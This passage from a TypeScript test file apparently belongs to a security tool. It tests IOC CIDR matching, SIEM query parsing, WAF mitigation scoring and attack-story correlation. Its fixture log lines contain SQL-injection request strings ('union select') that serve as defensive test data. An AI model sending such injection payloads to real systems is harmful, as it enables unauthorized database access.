    const iocs: SiemIocEntry[] = [
      {
        ioc_type: 'cidr',
        ioc_value: '::ffff:192.0.2.0/120',
        severity: 'high',
        confidence: 90,
        source: 'northwind-feed',
      },
      {
        ioc_type: 'cidr',
        ioc_value: '::ffff:203.0.113.10/128',
        severity: 'critical',
        confidence: 95,
        source: 'northwind-feed',
      },
    ];
    const index = compileIocIndex(iocs);
    expect(index.cidrV4ByPrefix.get(24)?.size).toBe(1);
    expect(index.cidrV4ByPrefix.get(32)?.size).toBe(1);
    expect(index.cidrV6ByPrefix.size).toBe(0);

    const makeIpEvent = (srcIp: string, seed: string): NormalizedSiemEvent => ({
      observed_at: '2026-12-28T12:00:00.000Z',
      source_type: 'waf_http',
      source_name: 'edge',
      category: 'http',
      action: 'request',
      outcome: 'logged',
      severity: 'info',
      src_ip: srcIp,
      tags: [],
      indicators: [],
      mitre_techniques: [],
      attrs: {},
      raw_digest: seed.padStart(64, 'c'),
    });

    const plainHit = matchSiemIocs([makeIpEvent('192.0.2.55', '1')], index);
    expect(plainHit).toHaveLength(1);
    expect(plainHit[0]?.ioc.ioc_value).toBe('::ffff:192.0.2.0/120');

    const mappedHit = matchSiemIocs([makeIpEvent('::ffff:192.0.2.55', '2')], index);
    expect(mappedHit).toHaveLength(1);
    expect(mappedHit[0]?.ioc.ioc_value).toBe('::ffff:192.0.2.0/120');

    const mappedHostHit = matchSiemIocs([makeIpEvent('::ffff:203.0.113.10', '3')], index);
    expect(mappedHostHit).toHaveLength(1);
    expect(mappedHostHit[0]?.ioc.ioc_value).toBe('::ffff:203.0.113.10/128');

    const miss = matchSiemIocs([makeIpEvent('192.0.3.1', '4')], index);
    expect(miss).toEqual([]);
  });

  it('round-trips reserved boolean words and free-text prefix wildcards in parseSiemQuery normalized output', () => {
    const roundTripCases = [
      '-AND',
      '-OR',
      '-NOT',
      '-"AND" AND "OR" AND "NOT"',
      'admin*',
      'NOT admin* AND path:/api/v1/*',
      'AND* AND severity:high',
    ];

    for (const raw of roundTripCases) {
      const first = parseSiemQuery(raw);
      expect(first.errors, raw).toEqual([]);
      const reparsed = parseSiemQuery(first.normalized);
      expect(reparsed.errors, `reparsed(${raw}) => ${first.normalized}`).toEqual([]);
      expect(
        reparsed.clauses.map(({ field, operator, value, negated }) => ({
          field,
          operator,
          value,
          negated,
        })),
        raw
      ).toEqual(
        first.clauses.map(({ field, operator, value, negated }) => ({
          field,
          operator,
          value,
          negated,
        }))
      );
    }

    expect(parseSiemQuery('-AND').normalized).toBe('NOT "AND"');
    expect(parseSiemQuery('-OR').normalized).toBe('NOT "OR"');
    expect(parseSiemQuery('-NOT').normalized).toBe('NOT "NOT"');
    expect(parseSiemQuery('admin* AND path:/api/v1/*').normalized).toBe(
      'admin* AND path:/api/v1/*'
    );
  });

  it('enforces target_scope hostname matching in WAF mitigation effectiveness scoring', () => {
    const deployedAt = '2026-12-26T00:00:00.000Z';
    const now = new Date('2026-12-28T00:00:00.000Z');
    const mitigation = {
      rule_name: 'waf-orders-sqli',
      target_scope: 'api.northwind.example/api/v1/orders',
      rule_mode: 'audit_only' as const,
      deployed_at: deployedAt,
    };

    const lines: string[] = [];
    // Only 5 matching requests on the scoped host (below 20-request traffic floor)
    for (let i = 0; i < 5; i += 1) {
      lines.push(
        JSON.stringify({
          RayID: `scoped-${i}`,
          EdgeStartTimestamp: '2026-12-27T10:00:00Z',
          ClientIP: `192.0.2.${i + 1}`,
          ClientRequestHost: 'api.northwind.example',
          ClientRequestMethod: 'GET',
          ClientRequestURI: `/api/v1/orders/${i}`,
          EdgeResponseStatus: 200,
          Action: 'allow',
        })
      );
    }
    // 50 requests on a DIFFERENT host sharing the same path AND even the same rule ID must be ignored
    for (let i = 0; i < 50; i += 1) {
      lines.push(
        JSON.stringify({
          RayID: `other-host-${i}`,
          EdgeStartTimestamp: '2026-12-27T11:00:00Z',
          ClientIP: '198.51.100.77',
          ClientRequestHost: 'other.northwind.example',
          ClientRequestMethod: 'GET',
          ClientRequestURI: `/api/v1/orders?id=${i}%20union%20select%201`,
          EdgeResponseStatus: 403,
          Action: 'block',
          RuleID: 'waf-orders-sqli',
        })
      );
    }

    const report = analyzeWafMitigationTelemetry(mitigation, parseSiemBatch(lines).events, { now });
    expect(report.total_scope_requests).toBe(5);
    expect(report.rule_matched_hits).toBe(0);
    expect(report.attack_hits).toBe(0);
    expect(report.blocked_hits).toBe(0);
    expect(report.promotion_readiness).toBe('insufficient_traffic');
  });

  it('keeps temporally separated runtime clusters as distinct stories when both share one open finding', () => {
    const sharedFinding = {
      id: randomUUID(),
      rule_id: 'panoptes:sqli-orders',
      title: 'SQL injection in orders endpoint',
      severity: 'high' as const,
      status: 'open',
      host: 'api-prod-01.northwind.example',
      route: '/api/v1/orders',
    };

    const batch = parseSiemBatch([
      JSON.stringify({
        RayID: 'cluster-a-1',
        EdgeStartTimestamp: '2026-12-28T08:00:00Z',
        ClientIP: '198.51.100.11',
        ClientRequestHost: 'api-prod-01.northwind.example',
        ClientRequestMethod: 'GET',
        ClientRequestURI: '/api/v1/orders?id=1%20union%20select%201',
        EdgeResponseStatus: 403,
        Action: 'block',
      }),
      JSON.stringify({
        RayID: 'cluster-b-1',
        EdgeStartTimestamp: '2026-12-28T14:00:00Z',
        ClientIP: '203.0.113.22',
        ClientRequestHost: 'api-prod-01.northwind.example',
        ClientRequestMethod: 'GET',
        ClientRequestURI: '/api/v1/orders?id=2%20union%20select%202',
        EdgeResponseStatus: 403,
        Action: 'block',
      }),
    ]);

    const stories = correlateCrossLayerAttackStory({
      siem_events: batch.events,
      open_findings: [sharedFinding],
      window_seconds: 1800,
    });

    expect(stories).toHaveLength(2);
    expect(stories[0]?.story_key).not.toBe(stories[1]?.story_key);
    for (const story of stories) {
      expect(story.layers_involved).toContain('waf_siem');
      expect(story.layers_involved).toContain('static_finding');
      expect(story.timeline.some((entry) => entry.ref_id === sharedFinding.id)).toBe(true);
    }
  });

  it('formats IPv6 /48 network buckets canonically with colon-separated hextets', () => {
    const v6Event: NormalizedSiemEvent = {
      observed_at: '2026-12-28T12:00:00.000Z',
      source_type: 'waf_http',
      source_name: 'edge',
      category: 'http',
      action: 'request',
      outcome: 'success',
      severity: 'info',
      src_ip: '2001:db8:abcd:1234::1',
      tags: [],
      indicators: [],
      mitre_techniques: [],
      attrs: {},
      raw_digest: 'd'.repeat(64),
    };

    const novelIdx = SIEM_BEHAVIORAL_FEATURE_NAMES.indexOf('novel_network_ratio');
    expect(novelIdx).toBeGreaterThanOrEqual(0);

    const matchingBaseline = siemAndEdrToBehavioralWindow({
      subject_kind: 'network',
      subject_id: '2001:db8:abcd:1234::1',
      siem_events: [v6Event],
      baseline: { known_networks: ['2001:db8:abcd::/48'] },
    });
    expect(matchingBaseline.feature_vector[novelIdx]).toBe(0);

    // Malformed unseparated hex string must NOT match canonical /48 bucket
    const legacyMalformed = siemAndEdrToBehavioralWindow({
      subject_kind: 'network',
      subject_id: '2001:db8:abcd:1234::1',
      siem_events: [v6Event],
      baseline: { known_networks: ['20010db8abcd::/48'] },
    });
    expect(legacyMalformed.feature_vector[novelIdx]).toBe(1);
  });
});
